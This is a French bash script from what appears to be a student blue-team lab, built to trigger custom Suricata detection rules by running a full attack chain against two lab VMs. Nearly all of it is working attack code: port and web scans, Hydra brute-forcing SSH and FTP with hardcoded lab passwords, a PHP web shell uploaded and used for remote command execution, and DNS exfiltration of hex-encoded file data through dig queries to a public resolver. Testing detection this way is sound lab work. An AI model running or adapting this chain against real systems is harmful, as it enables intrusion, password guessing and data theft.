#!/usr/bin/env bash
# Projet BlueTeam 3SI - Killchain de laboratoire
# A executer UNIQUEMENT depuis la VM attacker (10.10.10.10)
# Cibles : VM1=10.20.1.10, VM2=10.20.1.11
# Usage : ./attack-killchain.sh [preflight|recon|access|exec|exfil|all]

set -Eeuo pipefail

VM1="10.20.1.10"
VM2="10.20.1.11"
GW="10.10.10.1"
ATTACK_IF="eth1"
OUT_DIR="${OUT_DIR:-$HOME/blue-team-evidence}"
PHASE="${1:-all}"

# Comptes de LAB uniquement
SSH_USER="labadmin"
SSH_REAL_PASSWORD="P@ssw0rd123"
FTP_USER="ftpuser"
FTP_REAL_PASSWORD="ftpP@ss123"

mkdir -p "$OUT_DIR"
RUN_ID="$(date -u +%Y%m%dT%H%M%SZ)"
RUN_DIR="$OUT_DIR/$RUN_ID"
mkdir -p "$RUN_DIR"
LOG="$RUN_DIR/attack.log"

exec > >(tee -a "$LOG") 2>&1

hr() {
  printf '\n==================================================================\n'
  printf '>>> %s\n' "$1"
  printf '==================================================================\n'
}

info() { printf '[*] %s\n' "$*"; }
warn() { printf '[!] %s\n' "$*"; }

need() {
  command -v "$1" >/dev/null 2>&1 || {
    warn "Commande absente : $1"
    return 1
  }
}

ensure_route() {
  hr "ROUTAGE ATTAQUANT"
  sudo ip link set "$ATTACK_IF" up

  if ! ip -4 addr show dev "$ATTACK_IF" | grep -q '10\.10\.10\.10/24'; then
    sudo ip addr flush dev "$ATTACK_IF"
    sudo ip addr add 10.10.10.10/24 dev "$ATTACK_IF"
  fi

  sudo ip route replace 10.20.1.0/24 via "$GW" dev "$ATTACK_IF"
  ip route get "$VM1"
  ip route get "$VM2"
}

preflight() {
  hr "PREFLIGHT"

  local missing=0
  for cmd in ip ping curl nmap nikto hydra python3 sha256sum base64 xxd; do
    need "$cmd" || missing=1
  done

  if [[ "$missing" -ne 0 ]]; then
    warn "Installer les outils manquants avant le scenario."
    return 1
  fi

  ensure_route

  info "Verification du passage par pfSense"
  ping -c 1 -W 2 "$GW" || true

  info "Verification VM1"
  ping -c 1 -W 2 "$VM1" || true

  info "Verification VM2"
  ping -c 1 -W 2 "$VM2" || true
  timeout 3 bash -c "</dev/tcp/$VM2/21" && echo "VM2 TCP/21 accessible" || true
  timeout 3 bash -c "</dev/tcp/$VM2/80" && echo "VM2 TCP/80 accessible" || true

  info "Dossier de preuves : $RUN_DIR"
}

phase_recon() {
  hr "PHASE 1 - RECONNAISSANCE"

  info "Scan cible VM1"
  sudo nmap -Pn -sS -p 22,80 -oA "$RUN_DIR/recon_vm1" "$VM1" || true

  info "Scan cible VM2"
  sudo nmap -Pn -sS -p 21,22,80 -oA "$RUN_DIR/recon_vm2" "$VM2" || true

  info "Enumeration Web VM2"
  if command -v gobuster >/dev/null 2>&1 && [[ -r /usr/share/wordlists/dirb/common.txt ]]; then
    gobuster dir -u "http://$VM2/" \
      -w /usr/share/wordlists/dirb/common.txt \
      -o "$RUN_DIR/gobuster_vm2.txt" || true
  elif command -v dirb >/dev/null 2>&1; then
    dirb "http://$VM2/" /usr/share/wordlists/dirb/common.txt \
      -o "$RUN_DIR/dirb_vm2.txt" || true
  else
    warn "Ni gobuster ni dirb disponible."
  fi

  info "Declenchement attendu : SID 1000011, DROP HTTP"
  curl -v --max-time 6 \
    "http://$VM1/_api/v1/access-tokens" \
    -o "$RUN_DIR/sid1000011-response.txt" || true
}

phase_access() {
  hr "PHASE 2 - INITIAL ACCESS"

  # ---------------------------------------------------------------------------
  # 1. Reconnaissance Web VM2
  # ---------------------------------------------------------------------------
  info "Nikto sur VM2"

  nikto -h "http://$VM2/" \
    -output "$RUN_DIR/nikto_vm2.txt" || true


  # ---------------------------------------------------------------------------
  # 2. SSH VM1 - SID 1000012
  # ---------------------------------------------------------------------------
  info "Preparation du test SSH sur VM1"

  cat > "$RUN_DIR/ssh-passwords.txt" <<EOF
password
123456
admin
root
toor
$SSH_REAL_PASSWORD
EOF

  # La regle 1000012 compte les nouvelles connexions TCP/22.
  # On genere donc plusieurs connexions distinctes pour franchir
  # de facon deterministe le seuil detection_filter.
  info "Declenchement controle SID 1000012 : connexions TCP/22"

  for i in $(seq 1 6); do
    echo "    SSH connexion $i/6 vers $VM1:22"
    nc -z -w1 "$VM1" 22 || true
    sleep 0.5
  done

  info "SID 1000012 devrait maintenant apparaitre dans Suricata en DROP"

  # Hydra reproduit ensuite le scenario d'authentification SSH du lab.
  rm -f ./hydra.restore

  info "Test SSH avec Hydra sur VM1"

  hydra -I \
    -l "$SSH_USER" \
    -P "$RUN_DIR/ssh-passwords.txt" \
    -t 1 \
    -V \
    -f \
    "ssh://$VM1" \
    -o "$RUN_DIR/hydra_ssh.txt" || true


  # ---------------------------------------------------------------------------
  # 3. FTP VM2 - SID 1000014
  # ---------------------------------------------------------------------------
  info "Preparation du test FTP sur VM2"

  cat > "$RUN_DIR/ftp-passwords.txt" <<EOF
password
123456
admin
$FTP_REAL_PASSWORD
EOF

  # Meme principe que 1000012 :
  # SID 1000014 compte les nouvelles connexions TCP/21.
  info "Declenchement controle SID 1000014 : connexions TCP/21"

  for i in $(seq 1 6); do
    echo "    FTP connexion $i/6 vers $VM2:21"
    nc -z -w1 "$VM2" 21 || true
    sleep 0.5
  done

  info "SID 1000014 devrait maintenant apparaitre dans Suricata en DROP"

  info "Test FTP avec Hydra sur VM2"

  rm -f ./hydra.restore

  hydra -I \
    -l "$FTP_USER" \
    -P "$RUN_DIR/ftp-passwords.txt" \
    -t 1 \
    -V \
    -f \
    "ftp://$VM2" \
    -o "$RUN_DIR/hydra_ftp.txt" || true


  # ---------------------------------------------------------------------------
  # Resume
  # ---------------------------------------------------------------------------
  info "Phase Initial Access terminee"
  echo "    SID attendu 1000012 : SSH VM1"
  echo "    SID attendu 1000014 : FTP VM2"
}

phase_exec() {
  hr "PHASE 3 - EXECUTION / PERSISTENCE"

  cat > "$RUN_DIR/shell.php" <<'PHP'
<?php
if (isset($_REQUEST['c'])) {
    system($_REQUEST['c']);
}
echo "LAB_OK\n";
PHP

  info "Empreintes du fichier de test"
  md5sum "$RUN_DIR/shell.php" | tee "$RUN_DIR/shell.md5"
  sha256sum "$RUN_DIR/shell.php" | tee "$RUN_DIR/shell.sha256"

  info "Upload vers l'application volontairement vulnerable de VM2"
  curl -fsS -F "file=@$RUN_DIR/shell.php" \
    "http://$VM2/upload.php" | tee "$RUN_DIR/upload-result.txt"

  info "Verification controlee de l'execution distante"
  curl -fsS --get --data-urlencode 'c=id' \
    "http://$VM2/uploads/shell.php" | tee "$RUN_DIR/rce-id.txt"

  curl -fsS --get --data-urlencode 'c=hostname' \
    "http://$VM2/uploads/shell.php" | tee "$RUN_DIR/rce-hostname.txt"
}

webshell_cmd() {
  local cmd="$1"
  curl -fsS --get --data-urlencode "c=$cmd" \
    "http://$VM2/uploads/shell.php"
}

phase_exfil() {
  hr "PHASE 4 - EXFILTRATION DNS SIMULEE"

  info "Creation d'une donnee fictive sur VM2"
  webshell_cmd "printf 'secret-client-data-2026\\n' > /tmp/secret.txt && cat /tmp/secret.txt" \
    | tee "$RUN_DIR/secret-created.txt"

  info "Emission de labels DNS hexadecimaux de 50 caracteres"
  # La source est VM2 (10.20.1.11), donc la regle SID 1000013 s'applique.
  # La regle DROP doit empecher ces requetes de sortir normalement.
  DNS_CMD="HEX=\$(xxd -p /tmp/secret.txt | tr -d '\\n'); for p in \$(printf '%s' \"\$HEX\" | fold -w50); do dig +time=1 +tries=1 @8.8.8.8 \"\${p}.exfil.lab\"; done"
  webshell_cmd "$DNS_CMD" | tee "$RUN_DIR/dns-exfil-output.txt" || true

  info "Declenchement attendu : SID 1000013, DROP DNS."

  info "Recuperation HTTP d'un fichier inoffensif pour les preuves"
  webshell_cmd "cp /etc/hostname /var/www/html/uploads/hostname.txt && chmod 0644 /var/www/html/uploads/hostname.txt" \
    >/dev/null

  curl -fsS "http://$VM2/uploads/hostname.txt" \
    -o "$RUN_DIR/exfil_hostname.txt"
  cat "$RUN_DIR/exfil_hostname.txt"
  sha256sum "$RUN_DIR/exfil_hostname.txt" | tee "$RUN_DIR/exfil_hostname.sha256"
}

summary() {
  hr "RESUME"
  printf 'Dossier de preuves : %s\n' "$RUN_DIR"
  printf 'Alertes attendues cote pfSense :\n'
  printf '  SID 1000011 - probe HTTP /_api/v1/access-tokens\n'
  printf '  SID 1000012 - connexions SSH repetees vers VM1\n'
  printf '  SID 1000013 - labels DNS longs emis depuis VM2\n'
  printf '\nSur pfSense, surveiller avec :\n'
  printf '  sudo /usr/local/bin/monitor-suricata-custom.sh\n'
}

case "$PHASE" in
  preflight)
    preflight
    ;;
  recon)
    preflight
    phase_recon
    summary
    ;;
  access)
    preflight
    phase_access
    summary
    ;;
  exec)
    preflight
    phase_exec
    summary
    ;;
  exfil)
    preflight
    phase_exfil
    summary
    ;;
  all)
    preflight
    phase_recon
    phase_access
    phase_exec
    phase_exfil
    summary
    ;;
  *)
    echo "Usage: $0 [preflight|recon|access|exec|exfil|all]" >&2
    exit 2
    ;;
esac
